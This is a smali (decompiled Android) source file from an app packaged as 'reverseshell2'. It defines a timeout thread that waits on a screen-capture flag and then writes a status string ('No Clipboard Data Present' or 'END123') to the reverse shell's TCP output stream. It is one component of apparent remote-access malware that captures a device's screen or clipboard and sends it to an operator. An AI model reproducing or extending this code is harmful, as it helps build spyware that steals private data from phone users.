.class public Lcom/example/reverseshell2/tcpConnection$7;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;


# direct methods
.method public constructor <init>()V
    .locals 0

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 6

    :try_start_0
    const/4 v0, 0x0

    :goto_0
    sget-boolean v1, Lcom/example/reverseshell2/screenCapture;->finished:Z

    if-nez v1, :cond_end

    const/16 v1, 0x3c

    if-ge v0, v1, :cond_check

    const-wide/16 v2, 0x3e8

    invoke-static {v2, v3}, Ljava/lang/Thread;->sleep(J)V

    add-int/lit8 v0, v0, 0x1

    goto :goto_0

    :cond_check
    sget-boolean v1, Lcom/example/reverseshell2/screenCapture;->started:Z

    if-nez v1, :cond_end

    const/4 v1, 0x1

    sput-boolean v1, Lcom/example/reverseshell2/screenCapture;->finished:Z

    sget-object v1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string v2, "clip"

    sget-object v3, Lcom/example/reverseshell2/screenCapture;->mode:Ljava/lang/String;

    invoke-virtual {v2, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_shot_msg

    const-string v2, "No Clipboard Data Present\n"

    goto :cond_have_msg

    :cond_shot_msg
    const-string v2, "END123\n"

    :cond_have_msg
    const-string v3, "UTF-8"

    invoke-virtual {v2, v3}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/io/OutputStream;->write([B)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    :cond_end
    return-void
.end method
